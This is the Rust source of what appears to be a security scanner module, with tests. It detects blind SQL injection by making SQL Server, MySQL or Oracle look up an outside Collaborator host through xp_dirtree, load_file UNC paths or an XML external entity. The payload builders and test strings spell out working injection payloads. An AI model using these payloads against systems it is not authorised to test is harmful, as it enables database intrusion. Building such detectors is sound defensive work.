//! SQL injection that shows only as a call to an outside server (#2223): the
//! database is made to look up or fetch a name of the Collaborator server.
//! It finds a query whose result, errors and timing never reach the answer.
//! Nothing is read from the database and nothing is written on the server.

use super::callout::{Callout, call_out};
use super::*;

/// A database whose own functions reach the network.
#[derive(Clone, Copy)]
enum Database {
    SqlServer,
    MySql,
    Oracle,
}

/// The Collaborator slots of each database, plain and quoted, and how a report
/// calls it.
const DATABASES: [(&str, &str, Database, &str); 3] = [
    (
        "sqlms",
        "sqlmsq",
        Database::SqlServer,
        "Microsoft SQL Server",
    ),
    ("sqlmy", "sqlmyq", Database::MySql, "MySQL"),
    ("sqlora", "sqloraq", Database::Oracle, "Oracle"),
];

fn is_number(value: &str) -> bool {
    !value.is_empty() && value.bytes().all(|b| b.is_ascii_digit())
}

/// The slots of insertion point `idx`, one per database; a number also gets
/// the quoted form, since many queries put quotes round one.
pub(super) fn slots(idx: usize, value: &str) -> Vec<String> {
    let number = is_number(value);
    (DATABASES.iter())
        .flat_map(|(plain, quoted, ..)| [Some(*plain), number.then_some(*quoted)])
        .flatten()
        .map(|slot| format!("#{idx}:{slot}"))
        .collect()
}

/// `value` with the call to `host` appended: inside a quoted string, or after a
/// number.
fn payload(database: Database, value: &str, quoted: bool, host: &str) -> String {
    let quote = if quoted { "'" } else { "" };
    match database {
        // The UNC path of a directory listing, as a second statement.
        Database::SqlServer => {
            format!("{value}{quote};exec master..xp_dirtree '//{host}/a'--")
        }
        // Windows servers follow a UNC path; each backslash is escaped in SQL.
        // A balanced expression also fits an INSERT or a nested value.
        Database::MySql => {
            let call = format!("(select load_file('\\\\\\\\{host}\\\\a'))");
            // Minus, which skips neither side and needs no encoding.
            if quoted {
                format!("{value}'-{call}-'")
            } else {
                format!("{value}-{call}")
            }
        }
        // An external parameter entity in a document the query parses.
        Database::Oracle => {
            let xml = format!(
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % e SYSTEM \"http://{host}/\">%e;]>"
            );
            let call = format!("(select extractvalue(xmltype('{xml}'),'/l') from dual)");
            if quoted {
                format!("{value}'||{call}||'")
            } else {
                format!("{value}||{call}")
            }
        }
    }
}

/// Send each database's call from insertion point `pt`.
pub(super) fn probe(cx: &ScanCtx, st: &mut ScanState, pt: &mut PointRun) {
    let value = pt.ip.decoded_value();
    let number = is_number(&value);
    for (plain, quoted, database, named) in DATABASES {
        let detail = format!(
            "The value reaches a {named} query: the database looked up the Collaborator server's name, which it does when the injected SQL runs. An attacker who controls the query can usually read and change the data the application's account reaches. Use parameterised queries."
        );
        // A text value has only the quoted form, under the plain slot.
        let forms = if number {
            vec![(plain, false), (quoted, true)]
        } else {
            vec![(plain, true)]
        };
        for (slot, in_quotes) in forms {
            // Every one of the calls starts with a lookup.
            let callout = Callout {
                slot,
                proof: "DNS",
                issue: "SQL injection",
                detail: &detail,
            };
            call_out(cx, st, pt, callout, |host| {
                payload(database, &value, in_quotes, host)
            });
        }
    }
}

#[cfg(test)]
mod tests {
    use super::super::callout::lab;

    fn scan(body: &str) -> (std::sync::Arc<crate::net::Shared>, Vec<String>) {
        lab::scan(&["active.sql-injection-error"], "sql", body)
    }

    #[test]
    fn each_database_is_asked_to_call_and_named_when_it_does() {
        let (shared, sent) = scan("name=book");
        assert_eq!(sent.len(), 3, "{sent:?}");
        for (n, part) in [
            "book';exec master..xp_dirtree '//tok0.oast.test/a'--",
            "book'-(select load_file('\\\\\\\\tok1.oast.test\\\\a'))-'",
            "SYSTEM \"http://tok2.oast.test/\">",
        ]
        .into_iter()
        .enumerate()
        {
            assert!(sent[n].contains(part), "{}", sent[n]);
        }
        let found = shared
            .oob
            .match_interactions(&[super::super::named_vuln_tests::lookup("tok1")]);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name, "SQL injection");
        assert!(found[0].detail.contains("MySQL"), "{}", found[0].detail);
    }

    #[test]
    fn a_number_is_tried_bare_and_quoted() {
        let (_, sent) = scan("id=7");
        assert_eq!(sent.len(), 6, "{sent:?}");
        for (n, part) in [
            "id=7;exec master..xp_dirtree",
            "id=7';exec master..xp_dirtree",
            "id=7-(select load_file('\\\\\\\\tok2.oast.test\\\\a'))",
            "id=7'-(select load_file(",
            "id=7||(select",
            "id=7'||(select",
        ]
        .into_iter()
        .enumerate()
        {
            assert!(sent[n].contains(part), "{}", sent[n]);
        }
        // The bare forms leave nothing open behind them.
        assert!(sent[2].ends_with("\\a'))"), "{}", sent[2]);
        assert!(sent[4].ends_with("from dual)"), "{}", sent[4]);
    }
}
